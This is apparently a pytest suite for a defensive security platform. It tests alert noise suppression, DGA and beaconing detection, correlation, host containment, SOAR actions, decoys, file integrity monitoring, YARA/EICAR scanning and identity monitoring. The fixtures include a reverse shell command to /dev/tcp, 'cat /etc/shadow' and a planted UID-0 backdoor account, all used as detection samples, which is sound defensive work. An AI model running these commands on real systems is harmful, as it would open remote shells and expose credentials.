"""Comprehensive unit & integration tests for PR #33 SERAPH Real Defense Capabilities."""

from __future__ import annotations

import asyncio
import json
import os
import subprocess
import sys
import tarfile
import time
from pathlib import Path
from typing import Any, Dict, List
from unittest.mock import MagicMock, patch

import pytest

REPO_ROOT = Path(__file__).resolve().parents[2]
BACKEND_DIR = REPO_ROOT / "backend"
for p in (str(REPO_ROOT), str(BACKEND_DIR)):
    if p not in sys.path:
        sys.path.insert(0, p)


class _FakeCursor:
    def __init__(self, docs: List[Dict[str, Any]]):
        self._docs = list(docs)

    def sort(self, field: str, direction: int = -1):
        self._docs.sort(key=lambda d: str(d.get(field, "")), reverse=(direction < 0))
        return self

    async def to_list(self, limit: int = 100):
        return [dict(d) for d in self._docs[:limit]]


class _FakeCollection:
    def __init__(self):
        self.docs: List[Dict[str, Any]] = []

    def _matches(self, doc: Dict[str, Any], filt: Dict[str, Any]) -> bool:
        for k, v in (filt or {}).items():
            if isinstance(v, dict):
                if "$exists" in v and (k in doc) != bool(v["$exists"]):
                    return False
                if "$ne" in v and doc.get(k) == v["$ne"]:
                    return False
                if "$in" in v and doc.get(k) not in v["$in"]:
                    return False
            else:
                if doc.get(k) != v:
                    return False
        return True

    async def insert_one(self, doc: Dict[str, Any]):
        self.docs.append(dict(doc))
        return MagicMock(inserted_id=doc.get("id", len(self.docs)))

    async def find_one(self, filt: Dict[str, Any], projection=None):
        for d in self.docs:
            if self._matches(d, filt):
                return dict(d)
        return None

    def find(self, filt: Dict[str, Any] = None, projection=None):
        matched = [d for d in self.docs if self._matches(d, filt or {})]
        return _FakeCursor(matched)

    async def update_one(self, filt: Dict[str, Any], update: Dict[str, Any], upsert: bool = False):
        for d in self.docs:
            if self._matches(d, filt):
                for k, v in (update.get("$set") or {}).items():
                    d[k] = v
                for k, v in (update.get("$inc") or {}).items():
                    d[k] = (d.get(k) or 0) + v
                return MagicMock(matched_count=1, modified_count=1)
        if upsert:
            new_doc = dict(filt)
            for k, v in (update.get("$setOnInsert") or {}).items():
                new_doc[k] = v
            for k, v in (update.get("$set") or {}).items():
                new_doc[k] = v
            self.docs.append(new_doc)
            return MagicMock(matched_count=0, modified_count=0, upserted_id=new_doc.get("id"))
        return MagicMock(matched_count=0, modified_count=0)

    async def delete_one(self, filt: Dict[str, Any]):
        for idx, d in enumerate(self.docs):
            if self._matches(d, filt):
                self.docs.pop(idx)
                return MagicMock(deleted_count=1)
        return MagicMock(deleted_count=0)


class _FakeDB:
    def __init__(self):
        self.alerts = _FakeCollection()
        self.threats = _FakeCollection()
        self.incidents = _FakeCollection()
        self.agent_commands = _FakeCollection()
        self.blocked_ips = _FakeCollection()
        self.agents = _FakeCollection()
        self.quarantine_items = _FakeCollection()
        self.blocked_domains = _FakeCollection()
        self.threat_intel = _FakeCollection()


# =============================================================================
# 1. UNIFIED TELEMETRY PIPELINE, NOISE SUPPRESSION, DGA, BEACONING, HUNTING
# =============================================================================


def test_noise_suppression_falco_suricata_zeek():
    from backend.telemetry_pipeline import NoiseFilter, is_dga_domain

    # Falco pg_isready reading /etc/shadow suppressed
    falco_noise = {
        "rule": "Read sensitive file untrusted",
        "priority": "Warning",
        "output": "Sensitive file opened by pg_isready (/etc/shadow)",
        "output_fields": {
            "proc.name": "pg_isready",
            "proc.cmdline": "pg_isready -U postgres",
            "fd.name": "/etc/shadow",
            "container.name": "seraph-bloodhound-db",
        },
    }
    suppressed, reason = NoiseFilter.should_suppress_falco(falco_noise)
    assert suppressed is True
    assert "pg_isready" in (reason or "")

    # Real Falco reverse shell is NOT suppressed
    falco_real = {
        "rule": "SERAPH Linux Reverse Shell Spawned",
        "priority": "Critical",
        "output": "bash -i >& /dev/tcp/198.51.100.10/4444 0>&1",
        "output_fields": {"proc.name": "bash", "proc.cmdline": "bash -i >& /dev/tcp/198.51.100.10/4444 0>&1"},
    }
    assert NoiseFilter.should_suppress_falco(falco_real)[0] is False

    # Suricata MongoDB :27017 root id false positive suppressed
    suri_mongo = {
        "event_type": "alert",
        "src_ip": "172.18.0.5",
        "dest_ip": "172.18.0.2",
        "dest_port": 27017,
        "alert": {
            "signature_id": 2100498,
            "signature": "GPL ATTACK_RESPONSE id check returned root",
            "severity": 2,
        },
    }
    assert NoiseFilter.should_suppress_suricata(suri_mongo)[0] is True

    # Suricata sev-3 HTTP decoder noise suppressed
    suri_decoder = {
        "event_type": "alert",
        "src_ip": "172.18.0.5",
        "dest_ip": "172.18.0.6",
        "dest_port": 80,
        "alert": {
            "signature_id": 2221010,
            "signature": "SURICATA HTTP unable to match response to request",
            "severity": 3,
        },
    }
    assert NoiseFilter.should_suppress_suricata(suri_decoder)[0] is True

    # Real Suricata high-severity exploit alert NOT suppressed
    suri_real = {
        "event_type": "alert",
        "src_ip": "198.51.100.55",
        "dest_ip": "192.168.101.158",
        "dest_port": 22,
        "alert": {
            "signature_id": 2024001,
            "signature": "ET EXPLOIT Potential SSH RCE Attempt",
            "severity": 1,
        },
    }
    assert NoiseFilter.should_suppress_suricata(suri_real)[0] is False

    # Zeek internal Docker bridge beaconing suppressed, external allowed
    assert NoiseFilter.should_suppress_zeek_beacon("172.18.0.4", "172.18.0.5")[0] is True
    assert NoiseFilter.should_suppress_zeek_beacon("192.168.101.158", "198.51.100.77")[0] is False

    # Zeek DGA detector: benign domains NOT flagged, real DGA IS flagged
    for benign in (
        "detectportal.firefox.com",
        "byron230686-demo.hf.space",
        "api.github.com",
        "connectivity-check.ubuntu.com",
        "cloudflare.com",
        "myhost.tailnet.ts.net",
    ):
        flagged, _ = is_dga_domain(benign)
        assert flagged is False, f"Benign domain falsely flagged as DGA: {benign}"

    flagged_dga, metrics = is_dga_domain("xq7kz9m3v8p2w4n6b.top")
    assert flagged_dga is True, f"Real DGA not flagged: {metrics}"


def test_threat_hunting_t1071_no_benign_port443_noise():
    from backend.services.threat_hunting import ThreatHuntingEngine

    engine = ThreatHuntingEngine()
    # Benign HTTPS connection to Cloudflare/Google must NOT fire hunt-T1071.001
    benign_matches = engine.hunt_network({
        "remote_ip": "1.1.1.1",
        "remote_port": 443,
        "local_port": 54321,
        "process_name": "firefox",
    })
    assert all(m.rule_id != "hunt-T1071.001" for m in benign_matches)

    # Suspicious periodic beaconing with python-requests UA over 443 MUST fire
    c2_matches = engine.hunt_network({
        "remote_ip": "198.51.100.99",
        "remote_port": 443,
        "local_port": 54322,
        "user_agent": "python-requests/2.31.0",
        "periodic_interval": True,
    })
    assert any(m.rule_id == "hunt-T1071.001" for m in c2_matches)


@pytest.mark.asyncio
async def test_pipeline_dedup_sigma_and_incident_correlation():
    from backend.telemetry_pipeline import TelemetryPipeline
    from backend.sigma_engine import sigma_engine
    from backend.threat_correlation import ThreatCorrelationEngine

    db = _FakeDB()
    pipe = TelemetryPipeline(db=db, dedup_window_seconds=300, enable_es_indexing=False)

    # Verify live Sigma subset excludes Windows-only rules
    live_rules = sigma_engine.get_live_rules()
    assert all(str((r.get("logsource") or {}).get("product") or "").lower() != "windows" for r in live_rules)

    ev = {
        "source": "suricata",
        "title": "ET EXPLOIT Reverse Shell Callback",
        "rule_name": "ET EXPLOIT Reverse Shell Callback",
        "message": "bash -i >& /dev/tcp/198.51.100.55/4444 0>&1",
        "severity": "critical",
        "host_id": "lenovo-host",
        "source_ip": "198.51.100.55",
        "dest_ip": "192.168.101.158",
        "mitre_technique": "T1059",
        "mitre_tactic": "Execution",
    }
    r1 = await pipe.ingest_normalized_alert(dict(ev), evaluate_sigma=True, correlate=True)
    r2 = await pipe.ingest_normalized_alert(dict(ev), evaluate_sigma=True, correlate=False)
    assert r1["status"] == "created"
    assert r2["status"] == "deduplicated"
    assert len(db.alerts.docs) == 1
    assert db.alerts.docs[0]["hit_count"] == 2
    assert len(db.threats.docs) == 1

    # Add a second distinct alert from the same attacker IP on another tactic and correlate
    ev2 = {
        "source": "falco",
        "title": "Credential File Access",
        "rule_name": "Credential File Access",
        "message": "cat /etc/shadow",
        "severity": "high",
        "host_id": "lenovo-host",
        "source_ip": "198.51.100.55",
        "mitre_technique": "T1003",
        "mitre_tactic": "Credential Access",
    }
    await pipe.ingest_normalized_alert(ev2, evaluate_sigma=True, correlate=False)

    corr = ThreatCorrelationEngine()
    incidents = await corr.correlate_alerts_to_incidents(db, window_minutes=30)
    assert len(incidents) >= 1
    assert len(db.incidents.docs) >= 1
    inc = db.incidents.docs[0]
    assert "T1059" in inc["mitre_techniques"]
    assert "T1003" in inc["mitre_techniques"]
    assert inc["severity"] == "critical"


@pytest.mark.asyncio
async def test_mitre_honest_live_vs_catalog_coverage():
    from backend.routers import mitre_attack

    db = _FakeDB()
    with patch("backend.routers.dependencies.get_db", return_value=db):
        live_empty = await mitre_attack._compute_live_observed_coverage()
        assert live_empty["live_observed_techniques_count"] == 0

        await db.alerts.insert_one({"id": "a1", "mitre_technique": "T1059.004"})
        await db.incidents.insert_one({"id": "i1", "mitre_techniques": ["T1003", "T1059.004"]})
        live_obs = await mitre_attack._compute_live_observed_coverage()
        assert live_obs["live_observed_techniques_count"] == 2
        assert set(live_obs["live_observed_techniques"]) == {"T1003", "T1059.004"}


# =============================================================================
# 2. UNIFIED AGENT HOST VISIBILITY & CONTAINMENT + BACKEND BLOCK_IP + SOAR
# =============================================================================


def test_agent_host_proc_visibility_isolation_kill_triage_quarantine(tmp_path: Path):
    from unified_agent.core.host_containment import (
        collect_host_processes,
        isolate_host,
        unisolate_host,
        kill_process_tree,
        capture_triage_bundle,
        quarantine_file_safe,
        restore_quarantine_file_safe,
    )

    # 1. Synthetic /host/proc parsing
    fake_proc = tmp_path / "proc"
    p100 = fake_proc / "100"
    p100.mkdir(parents=True)
    (p100 / "status").write_text("Name:\tsshd\nPPid:\t1\nUid:\t0\t0\n", encoding="utf-8")
    (p100 / "cmdline").write_bytes(b"/usr/sbin/sshd\x00-D\x00")
    p200 = fake_proc / "200"
    p200.mkdir(parents=True)
    (p200 / "status").write_text("Name:\tarda-bombadil\nPPid:\t1\nUid:\t0\t0\n", encoding="utf-8")
    (p200 / "cmdline").write_bytes(b"/usr/local/libexec/arda/arda-bombadil\x00")

    procs = collect_host_processes(proc_root=str(fake_proc))
    names = {p["name"] for p in procs}
    assert "sshd" in names and "arda-bombadil" in names

    # 2. isolate_host dry-run strictly preserves loopback, Tailscale, ESTABLISHED, SSH, backend
    iso = isolate_host(backend_url="https://127.0.0.1:3443", ssh_port=22, dry_run=True)
    assert iso["isolated"] is True
    rules_text = "\n".join(iso["rules"])
    assert "127.0.0.0/8" in rules_text
    assert "100.64.0.0/10" in rules_text
    assert "ESTABLISHED,RELATED" in rules_text
    assert "--dport 22" in rules_text
    assert unisolate_host(dry_run=True)["unisolated"] is True

    # 3. kill_process_tree safety denylist protects PID 1, sshd, and arda*
    assert kill_process_tree(1, proc_root=str(fake_proc), dry_run=True)["blocked_by_safety"] is True
    assert kill_process_tree(100, proc_root=str(fake_proc), dry_run=True)["blocked_by_safety"] is True
    assert kill_process_tree(200, proc_root=str(fake_proc), dry_run=True)["blocked_by_safety"] is True

    # 4. kill_process_tree actually kills a real dummy subprocess
    dummy = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(30)"])
    try:
        kres = kill_process_tree(dummy.pid, grace_seconds=1.0, dry_run=False)
        assert kres["killed"] is True
        dummy.wait(timeout=5)
    finally:
        if dummy.poll() is None:
            dummy.kill()

    # 5. capture_triage_bundle produces valid .tar.gz with SHA-256 manifest
    sample = tmp_path / "sample.txt"
    sample.write_text("forensic artifact", encoding="utf-8")
    triage = capture_triage_bundle(triage_dir=str(tmp_path / "triage"), proc_root=str(fake_proc), extra_files=[str(sample)])
    assert triage["captured"] is True
    assert Path(triage["bundle_path"]).exists()
    with tarfile.open(triage["bundle_path"], "r:gz") as tar:
        members = set(tar.getnames())
        assert {"manifest.json", "processes.json", "sockets.json", "system_metadata.json", "file_hashes.json"}.issubset(members)

    # 6. quarantine_file_safe refuses /etc/arda, quarantines & restores normal file with SHA-256 check
    fake_arda = Path("/etc/arda/nonexistent_guard_test")
    # Also test protected path guard directly
    from unified_agent.core.host_containment import _is_protected_path
    assert _is_protected_path(Path("/etc/arda/policy.json")) is True
    assert _is_protected_path(Path("/usr/bin/python3")) is True

    target = tmp_path / "suspicious_drop.bin"
    target.write_bytes(b"malicious-payload-test-bytes")
    qdir = tmp_path / "quarantine"
    qres = quarantine_file_safe(str(target), quarantine_dir=str(qdir))
    assert qres["quarantined"] is True
    assert not target.exists()
    assert Path(qres["quarantine_path"]).exists()

    rres = restore_quarantine_file_safe(qres["quarantine_id"], quarantine_dir=str(qdir))
    assert rres["restored"] is True
    assert target.exists()
    assert target.read_bytes() == b"malicious-payload-test-bytes"


@pytest.mark.asyncio
async def test_backend_block_ip_safety_and_soar_real_execution(tmp_path: Path):
    from backend.threat_response import FirewallManager, ResponseStatus
    from backend.soar_engine import SOAREngine, PlaybookStep, PlaybookAction

    db = _FakeDB()
    await db.agents.insert_one({"agent_id": "82a9427bdca71ef5", "status": "IN_SYNC"})

    # Safety allowlist refuses loopback, Tailscale, RFC1918 gateway, DNS
    for safe_ip in ("127.0.0.1", "100.113.55.14", "192.168.101.1", "1.1.1.1", "8.8.8.8"):
        res = await FirewallManager.block_ip(safe_ip, reason="test", db=db)
        assert res.status == ResponseStatus.FAILED
        assert res.details.get("blocked_by_safety") is True

    # Real external attacker IP routes through unified agent command queue + persists in MongoDB
    res_ok = await FirewallManager.block_ip("198.51.100.42", reason="c2_beacon", db=db)
    assert res_ok.status == ResponseStatus.SUCCESS
    assert res_ok.details["delivery"] == "unified_agent_command_queue"
    assert len(db.agent_commands.docs) == 1
    assert db.agent_commands.docs[0]["command_type"] == "block_ip"
    assert db.agent_commands.docs[0]["agent_id"] == "82a9427bdca71ef5"
    assert len(db.blocked_ips.docs) == 1
    assert db.blocked_ips.docs[0]["ip"] == "198.51.100.42"

    # Real SOAR actions execute instead of returning paper strings
    soar = SOAREngine()
    # Mock outbound gate as allowed so we verify real execution path
    soar._check_outbound_gate = MagicMock(side_effect=lambda **kw: asyncio.sleep(0, result={"status": "allowed"}))

    r_alert = await soar._execute_action(
        PlaybookStep(action=PlaybookAction.SEND_ALERT, params={"priority": "high", "title": "SOAR Real Alert"}),
        {"host_id": "82a9427bdca71ef5"},
        execution_id="exec_1",
        db=db,
    )
    assert r_alert["status"] == "sent"
    assert r_alert["persisted"] is True
    assert len(db.alerts.docs) == 1

    r_kill = await soar._execute_action(
        PlaybookStep(action=PlaybookAction.KILL_PROCESS_TREE, params={"pid": 4242}),
        {"host_id": "82a9427bdca71ef5"},
        execution_id="exec_2",
        db=db,
    )
    assert r_kill["status"] == "dispatched"
    assert r_kill["command_type"] == "kill_process_tree"

    q_target = tmp_path / "soar_malware.bin"
    q_target.write_bytes(b"soar-quarantine-test")
    r_quar = await soar._execute_action(
        PlaybookStep(action=PlaybookAction.QUARANTINE_FILE, params={"path": str(q_target)}),
        {"host_id": "82a9427bdca71ef5"},
        execution_id="exec_3",
        db=db,
    )
    assert r_quar["status"] == "quarantined"
    assert not q_target.exists()
    assert len(db.quarantine_items.docs) == 1

    r_iso = await soar._execute_action(
        PlaybookStep(action=PlaybookAction.ISOLATE_ENDPOINT, params={"dry_run": True}),
        {"host_id": "82a9427bdca71ef5"},
        execution_id="exec_4",
        db=db,
    )
    assert r_iso["status"] == "dispatched"
    assert any(c["command_type"] == "isolate_host" for c in db.agent_commands.docs)


# =============================================================================
# 3. ACTIVE DEFENSES: DECOY, FIM, YARA, LOCAL LLM, EXTENSION, IDENTITY, HYGIENE
# =============================================================================


@pytest.mark.asyncio
async def test_deception_decoy_fim_yara_and_identity(tmp_path: Path):
    from backend.deception_engine import DecoyListenerManager
    from backend.ransomware_protection import FileIntegrityMonitor
    from backend.yara_scanner import AutomatedYaraScanner
    from backend.identity_protection import LinuxHostIdentityMonitor
    from backend.telemetry_pipeline import telemetry_pipeline

    db = _FakeDB()
    telemetry_pipeline.set_database(db)
    telemetry_pipeline._dedup_cache.clear()

    # 1. Real async TCP decoy listener -> contact -> alert
    decoys = DecoyListenerManager(bind_host="127.0.0.1", db=db)
    ports = await decoys.start({"test_ssh": {"port": 0, "banner": b"SSH-2.0-TestDecoy\r\n", "mitre": "T1021.004"}})
    try:
        port = ports["test_ssh"]
        reader, writer = await asyncio.open_connection("127.0.0.1", port)
        banner = await asyncio.wait_for(reader.read(64), timeout=2.0)
        writer.write(b"SSH-2.0-Attacker\r\n")
        await writer.drain()
        writer.close()
        await writer.wait_closed()
        assert b"SSH-2.0-TestDecoy" in banner
        await asyncio.sleep(0.15)
        assert any(a["source"] == "deception_decoy" for a in db.alerts.docs)
    finally:
        await decoys.stop()

    # 2. Real FIM baseline -> modification -> alert
    fim_dir = tmp_path / "fim_watch"
    fim_dir.mkdir()
    watched = fim_dir / "app.conf"
    watched.write_text("mode=secure\n", encoding="utf-8")
    fim = FileIntegrityMonitor(watched_paths=[str(fim_dir)], db=db)
    assert fim.build_baseline()["baselined_files"] == 1
    watched.write_text("mode=tampered\n", encoding="utf-8")
    fim_events = await fim.check_integrity()
    assert len(fim_events) == 1
    assert fim_events[0]["event_type"] == "fim_modified"
    assert any(a["source"] == "fim" for a in db.alerts.docs)

    # 3. Automated YARA drop scanner -> EICAR match -> alert (and deduplicated on rescan)
    drop_dir = tmp_path / "drops"
    drop_dir.mkdir()
    eicar = drop_dir / "eicar_test.txt"
    eicar.write_text("X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*", encoding="utf-8")
    scanner = AutomatedYaraScanner(watch_dirs=[str(drop_dir)])
    hits1 = await scanner.scan_directories(db=db)
    assert len(hits1) >= 1
    assert any(a["source"] == "yara_automated" for a in db.alerts.docs)
    hits2 = await scanner.scan_directories(db=db)
    assert len(hits2) == 0  # deduplicated

    # 4. LinuxHostIdentityMonitor -> UID-0, group drift, authorized_keys tamper, auth burst
    fake_passwd = tmp_path / "passwd"
    fake_passwd.write_text("root:x:0:0:root:/root:/bin/bash\nbackdoor:x:0:0::/tmp:/bin/sh\n", encoding="utf-8")
    fake_group = tmp_path / "group"
    fake_group.write_text("sudo:x:27:byron,intruder\n", encoding="utf-8")
    ssh_dir = tmp_path / "ssh"
    ssh_dir.mkdir()
    ak = ssh_dir / "authorized_keys"
    ak.write_text("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA orig\n", encoding="utf-8")
    auth_log = tmp_path / "auth.log"
    auth_log.write_text(
        "\n".join(f"Dec 24 00:01:0{i} host sshd[99]: Failed password for root from 203.0.113.9 port 4444" for i in range(6)),
        encoding="utf-8",
    )

    id_mon = LinuxHostIdentityMonitor(
        passwd_path=str(fake_passwd),
        group_path=str(fake_group),
        auth_log_path=str(auth_log),
        ssh_dirs=[str(ssh_dir)],
        expected_privileged_users={"sudo": {"byron"}},
        auth_burst_threshold=5,
    )
    # Prime authorized_keys baseline, then tamper
    id_mon.check_authorized_keys()
    ak.write_text("ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAA attacker\n", encoding="utf-8")
    audit = await id_mon.run_audit(db=db, emit_alerts=True)
    ftypes = {f["type"] for f in audit["findings"]}
    assert "unexpected_uid0_account" in ftypes
    assert "privilege_group_drift" in ftypes
    assert "ssh_authorized_keys_modified" in ftypes
    assert "ssh_auth_failure_burst" in ftypes
    assert any(a["source"] == "linux_identity_monitor" for a in db.alerts.docs)


def test_local_llm_model_selection_and_fallback(monkeypatch):
    from backend.ai.ollama_client import OllamaClient

    monkeypatch.delenv("LOCAL_LLM_MODEL", raising=False)
    monkeypatch.delenv("OLLAMA_MODEL", raising=False)
    client = OllamaClient(base_url="http://127.0.0.1:11434")
    assert client.model == "qwen2.5:3b"

    # Prefers qwen2.5:3b when present, falls back to llama3.2:1b when only that is present
    with patch.object(client, "get_tags", return_value={"models": [{"name": "llama3.2:1b"}]}):
        assert client.resolve_model() == "llama3.2:1b"

    with patch.object(client, "get_tags", return_value={"models": [{"name": "llama3.2:1b"}, {"name": "qwen2.5:3b"}]}):
        assert client.resolve_model() == "qwen2.5:3b"

    # Deterministic fallback when disabled
    monkeypatch.setenv("LOCAL_LLM_ENABLED", "false")
    triage = client.triage_alert({"severity": "critical", "title": "Reverse Shell", "source": "falco", "mitre_technique": "T1059"})
    assert triage["method"] == "deterministic_fallback"
    assert triage["priority"] == "P1-Immediate"


def test_browser_extension_url_fix_and_phishing_heuristics():
    from backend.routers.extension import evaluate_domain_risk, MALICIOUS_DOMAINS

    # No hardcoded placeholder domains
    assert "malware-site.com" not in MALICIOUS_DOMAINS

    # Real phishing heuristics catch punycode homograph and brand-lure subdomains
    assert evaluate_domain_risk("xn--pypal-4ve.com")["is_malicious"] is True
    assert evaluate_domain_risk("paypal.login-verify.evil-domain.xyz")["is_malicious"] is True
    assert evaluate_domain_risk("198.51.100.7", "http://198.51.100.7/login/verify")["is_malicious"] is True
    assert evaluate_domain_risk("github.com")["is_malicious"] is False

    # Verify extension background.js fixed the broken location.hostname:8001 bug
    bg_js = (REPO_ROOT / "frontend/public/downloads/seraph-extension/background.js").read_text(encoding="utf-8")
    assert "location.hostname" not in bg_js
    assert "https://127.0.0.1:3443" in bg_js
    assert "/api/extension/blocklist" in bg_js


def test_arkime_hygiene_and_sensor_config_templates():
    compose = (REPO_ROOT / "docker-compose.yml").read_text(encoding="utf-8")
    # Arkime must NOT pass elasticsearch or passwordSecret as -o CLI args
    assert '-o "elasticsearch=' not in compose
    assert '-o "passwordSecret=' not in compose
    assert "chmod 600" in compose and "arkime-runtime.ini" in compose

    falco_local = (REPO_ROOT / "config/falco_rules.local.yaml").read_text(encoding="utf-8")
    assert "pg_isready" in falco_local
    assert "Read sensitive file untrusted" in falco_local

    suri_thresh = (REPO_ROOT / "config/suricata-threshold.config").read_text(encoding="utf-8")
    assert "2100498" in suri_thresh
